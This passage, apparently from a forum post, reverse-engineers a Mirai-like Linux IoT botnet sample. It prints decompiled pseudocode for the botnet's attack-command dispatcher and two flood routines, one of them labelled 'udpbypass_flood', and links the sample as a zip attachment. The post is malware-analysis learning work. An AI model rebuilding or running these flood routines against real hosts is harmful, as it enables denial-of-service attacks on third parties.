              if ( i <= 0 )
              {
LABEL_32:
                v27 = sub_416830();
                v28 = v32;
                *v27 = 0;
                sub_400324(v4, v28, v5, v31, i, v33);
                sub_419450(v31);
                if ( i <= 0 )
                {
LABEL_31:
                  sub_419450(v33);
                  return;
                }
              }
              else
              {
                if ( n2 != 1 )
                {
                  v14 = v33;
                  *(_BYTE *)(v33 + 4) = v9[1];
                  if ( n2 != 2 )
                  {
                    i_1 = v9[2];
                    i_3 = n2 - 3;
                    if ( (int)(n2 - 3) >= i_1 )
                    {
                      v17 = v33;
                      v18 = (int)(v9 + 3);
                      v19 = v14 + 8;
                      i_2 = 0;
                      do
                      {
                        v23 = calloc(i_1 + 1, 1);
                        *(_DWORD *)v17 = v23;
                        v17 = v19;
                        ++i_2;
                        v19 += 8;
                        if ( !v23 )
                          break;
                        strcpy(v23, v18, i_1);
                        v21 = i_3 - i_1;
                        v22 = (_BYTE *)(i_1 + v18);
                        i_3 = i_3 - i_1 - 2;
                        v18 += i_1 + 2;
                        if ( i_2 == i )
                          goto LABEL_32;
                        if ( !v21 )
                          break;
                        *(_BYTE *)(v17 + 4) = *v22;
                        if ( v21 == 1 )
                          break;
                        i_1 = (unsigned __int8)v22[1];
                      }
                      while ( i_3 >= i_1 );
                    }
                  }
                }
                sub_419450(v31);
              }
              v24 = (int *)v33;
              for ( j = 0; j != i; ++j )
              {
                v26 = *v24;
                v24 += 2;
                if ( v26 )
                  sub_419450(v26);
              }
              goto LABEL_31;
            }
          }
        }
      }
    }
  }
}
```

这是一个攻击函数的判断函数，从dword_4631C4判断是否为指定的函数，这块内存则是在程序刚开始时通过sub_400950写入的

```python
int *__fastcall sub_400324(int a1, int a2, int a3, int a4, unsigned __int8 i, int a6)
{
  int v8; // $s1
  int v9; // $s2
  int v10; // $a3
  int v11; // $a2
  int v12; // $a1
  int v13; // $a0
  int v14; // $v1
  int *result; // $v0
  int v16; // $v1
  int v17; // $a3
  int v18; // $a2
  int v19; // $a1
  int v20; // $a0
  int ppid; // $v0
  int v22; // $a3
  int v23; // $a2
  int v24; // $v1
  int v25; // $a0
  int v26; // $a1

  v8 = (unsigned __int8)a2;
  v9 = (unsigned __int8)a3;
  v14 = fork(a1, a2, a3, a4);
  result = &dword_463174;
  dword_463174 = v14;
  if ( v14 != -1 && v14 <= 0 )
  {
    v16 = fork(v13, v12, v11, v10);
    dword_463170 = v16;
    if ( v16 != -1 )
    {
      if ( v16 )
      {
        if ( byte_4631C0 )
        {
          v24 = dword_4631C4;
          v25 = *(_DWORD *)dword_4631C4;
          v26 = 0;
          if ( *(unsigned __int8 *)(*(_DWORD *)dword_4631C4 + 4) == v8 )
          {
LABEL_11:
            (*(void (__fastcall **)(int, int, _DWORD, int))v25)(v9, a4, i, a6);
          }
          else
          {
            while ( (unsigned __int8)byte_4631C0 != ++v26 )
            {
              v25 = *(_DWORD *)(v24 + 4);
              v24 += 4;
              if ( *(unsigned __int8 *)(v25 + 4) == v8 )
                goto LABEL_11;
            }
          }
        }
      }
      else
      {
        sub_41A6E0(a1);
        ppid = getppid(v20, v19, v18, v17);
        kill(ppid, 9, v23, v22);
      }
    }
    sub_41A5F0(0);
  }
  return result;
}
```

## sub_400950

sub_400950注册了20个工具函数，根据攻击者的指令来决定调用哪个攻击函数

![Snipaste\_2026-11-30\_21-39-32](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/eb9ec20739bf4b71.png)

在这里简单分析了几个攻击函数

sub_406B3C：创建 UDP Socket，向目标持续发送可变长度的数据

```python
int __fastcall sub_406B3C(unsigned __int8 a1, int a2, unsigned __int8 a3, int a4)
{
  char **v5; // $t0
  int v6; // $s0
  signed int v8; // $s4
  char **v9; // $a2
  char *v10; // $v0
  char *v11; // $v1
  char *v12; // $a0
  char *v13; // $a1
  int *v14; // $fp
  int v15; // $s7
  int n0xFFFF; // $s3
  int *v17; // $s6
  int v18; // $s1
  int *v19; // $s2
  int v20; // $s5
  int v21; // $a3
  int v22; // $v0
  int n0xFFFF_1; // $v1
  int v24; // $a3
  int result; // $v0
  int v26; // $a3
  int v27; // $s0
  int v28; // $a3
  int *v29; // $s2
  unsigned int v30; // $s3
  int v31; // $hi
  int v32; // $s1
  int v33; // $s0
  int v34; // $v0
  int v35; // [sp+18h] [-70h] BYREF
  int v36; // [sp+1Ch] [-6Ch]
  int v37; // [sp+20h] [-68h]
  int v38; // [sp+24h] [-64h]
  char v39; // [sp+28h] [-60h] BYREF
  int n0xFFFF_2; // [sp+80h] [-8h]
  int *v41; // [sp+84h] [-4h]

  v5 = &off_4626B8;                             // "\r\n\r\n"
  v6 = a3;
  v8 = a1;
  v9 = (char **)&v39;
  do
  {
    v10 = *v5;
    v11 = v5[1];
    v12 = v5[2];
    v13 = v5[3];
    v5 += 4;
    *v9 = v10;
    v9[1] = v11;
    v9[2] = v12;
    v9[3] = v13;
    v9 += 4;
  }
  while ( v5 != (char **)&off_462708 );
  *v9 = *v5;
  v14 = (int *)calloc(v8, 4);
  v15 = calloc(v8, 4);
  n0xFFFF_2 = (unsigned __int16)sub_4008DC(v6, a4, 7, 0xFFFF);
  n0xFFFF = (unsigned __int16)sub_4008DC(v6, a4, 6, 0xFFFF);
  sub_4008DC(v6, a4, 0, 1024);
  sub_4008DC(v6, a4, 1, 1);
  v35 = 0;
  v36 = 0;
  v37 = 0;
  v38 = 0;
  if ( n0xFFFF == 0xFFFF )
  {
    LOWORD(n0xFFFF) = xor_shift_rand();
    if ( v8 > 0 )
      goto LABEL_5;
    v17 = &v35;
LABEL_12:
    while ( v8 <= 0 )
      ;
    while ( 1 )
    {
      v29 = (int *)v15;
      v30 = 0;
      v31 = 0;
      do
      {
        v32 = *v29++;
        v33 = v17[v30 - 21 * ((v31 + ((v30 - v31) >> 1)) >> 4) + 4];
        ++v30;
        v34 = sub_418880(v33);
        send(v32, v33, v34 + 1, 0x4000);
        v31 = (2249744775u * (unsigned __int64)v30) >> 32;
      }
      while ( v30 != v8 );
    }
  }
  v17 = &v35;
  if ( v8 <= 0 )
    goto LABEL_12;
LABEL_5:
  v18 = a2;
  v19 = (int *)v15;
  v20 = 0;
  v41 = &v35;
  while ( 1 )
  {
    v22 = calloc(0xFFFFu, 1);
    n0xFFFF_1 = n0xFFFF_2;
    *v14 = v22;
    *(_WORD *)(v18 + 2) = n0xFFFF_1 == 0xFFFF ? xor_shift_rand() : (unsigned __int16)n0xFFFF_1;
    v17 = v41;
    // ;0x2 -> AF_INET
    // 0x1 -> SOCK_STREAM
    result = socket(2, 1, 0, v21);
    ++v20;
    *v19 = result;
    if ( result == -1 )
      return result;
    HIWORD(v35) = 2;
    LOWORD(v35) = n0xFFFF;
    v36 = 0;
    bind(result, (int)v17, 16, v24);
    ++v14;
    if ( *(unsigned __int8 *)(v18 + 20) >= 0x20u )
    {
      connect(*v19++, v18, 16, v26);
      v18 += 24;
      if ( v20 == v8 )
        goto LABEL_12;
    }
    else
    {
      v27 = *(_DWORD *)(v18 + 16);
      *(_DWORD *)(v18 + 4) = v27 + (xor_shift_rand() >> *(_BYTE *)(v18 + 20));
      connect(*v19++, v18, 16, v28);
      v18 += 24;
      if ( v20 == v8 )
        goto LABEL_12;
    }
  }
}
```

sub_403190：使用 UDP Socket，存在专门的 UDP Bypass 攻击分支及日志字符串

```python
int __fastcall sub_403190(
        char *_104.105.18.197,
        unsigned __int8 a2,
        unsigned __int16 a3,
        unsigned __int16 a4,
        unsigned __int16 n8,
        unsigned int a6,
        int a7)
{
  int v7; // $s1
  int v8; // $s0
  int pid; // $v0
  int v11; // $s6
  int v12; // $a3
  int v13; // $s2
  int v14; // $a3
  int result; // $v0
  int v16; // $a3
  int v17; // $a3
  int v18; // $a2
  int v19; // $a1
  int v20; // $a0
  int v21; // $v0
  int *v22; // $s1
  int v23; // $a3
  int v24; // $a2
  int v25; // $v0
  int v26; // $v0
  int n4; // $s0
  int n4_1; // $s0
  int v29; // $a3
  int v30; // $a2
  int v31; // $a1
  int v32; // $a0
  int ppid; // $v0
  int v34; // $a3
  int v35; // $a2
  _DWORD v36[4]; // [sp+18h] [-20h] BYREF
  int n0x20000; // [sp+28h] [-10h] BYREF
  int inited; // [sp+2Ch] [-Ch]
  int v39; // [sp+30h] [-8h]
  int v40; // [sp+34h] [-4h]

  v7 = a3;
  v8 = a4;
  v11 = a2;
  pid = getpid((int)_104.105.18.197, a2, a3, a4);
  sub_416920("[udpbypass_flood] started: ('%d')\n", pid);
  // ;0x2 -> AF_INET
  // 0x1 -> SOCK_STREAM
  // 0x11 -> IPPROTO_UDP
  v13 = socket(2, 1, 17, v12);
  result = -1;
  if ( v13 != -1 )
  {
    v36[0] = 0x20000;
    memset(&v36[1], 0, 12);
    if ( !v8 )
      LOWORD(v8) = xor_random(1024, 0xFFFF);
    LOWORD(v36[0]) = v8;
    bind(v13, (int)v36, 16, v14);
    n0x20000 = 0x20000;
    inited = 0;
    v39 = 0;
    v40 = 0;
    if ( !v7 )
      LOWORD(v7) = xor_random(1024, 0xFFFF);
    LOWORD(n0x20000) = v7;
    inited = init_addr(_104.105.18.197);
    connect(v13, (int)&n0x20000, 16, v16);
    v21 = calloc(0x5F8u, 1);
    v22 = (int *)v21;
    if ( a7 )
      sub_4182E0(v21, a7, n8);
    if ( fork(v20, v19, v18, v17) )
    {
      if ( a7 )
      {
        if ( !a6 )
        {
          while ( 1 )
          {
            v25 = xor_random(1, 128);
            send(v13, (int)v22, n8 + v25, 0x4000);
          }
        }
        while ( 1 )
        {
          v26 = xor_random(1, 128);
          send(v13, (int)v22, n8 + v26, 0x4000);
          usleep(a6);
        }
      }
      if ( !a6 )
      {
        while ( 1 )
        {
          n4 = n8 + xor_random(1, 128);
          sub_40D110(v22, n4);
          send(v13, (int)v22, n4, 0x4000);
        }
      }
      while ( 1 )
      {
        n4_1 = n8 + xor_random(1, 128);
        sub_40D110(v22, n4_1);
        send(v13, (int)v22, n4_1, 0x4000);
        usleep(a6);
      }
    }
    prctl1(1, 9, v24, v23);
    sub_41A6E0(v11);
    ppid = getppid(v32, v31, v30, v29);
    kill(ppid, 9, v35, v34);
    sub_41A5F0(0);
  }
  return result;
}
```

## 结语

这个程序时具有 Mirai家族特征的 Linux IoT 僵尸网络 C2程序，在分析过程中确实遇到了很多困难，很多地方都是问的ai，但是作为我的第一次较为完整的恶意程序分析，确实收获到了很多东西

受限于个人目前的技术水平，本文仍可能存在分析不够深入或理解有误的地方，欢迎各位师傅批评指正。

希望以此次分析为起点，在后续的学习中不断积累恶意软件分析经验，进一步提升对复杂二进制程序的分析能力。

[#调试逆向](https://bbs.kanxue.com/forum-4-1-1.htm) [#病毒木马](https://bbs.kanxue.com/forum-4-1-6.htm)

## 附件

- [900f628cdbf9a814a8cdfb059b788b03952f3de51ed79eec0faada6ff991901b.zip](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/attach/2026/12/be020d764ffaddbd.zip) （60.21kb，0次下载）
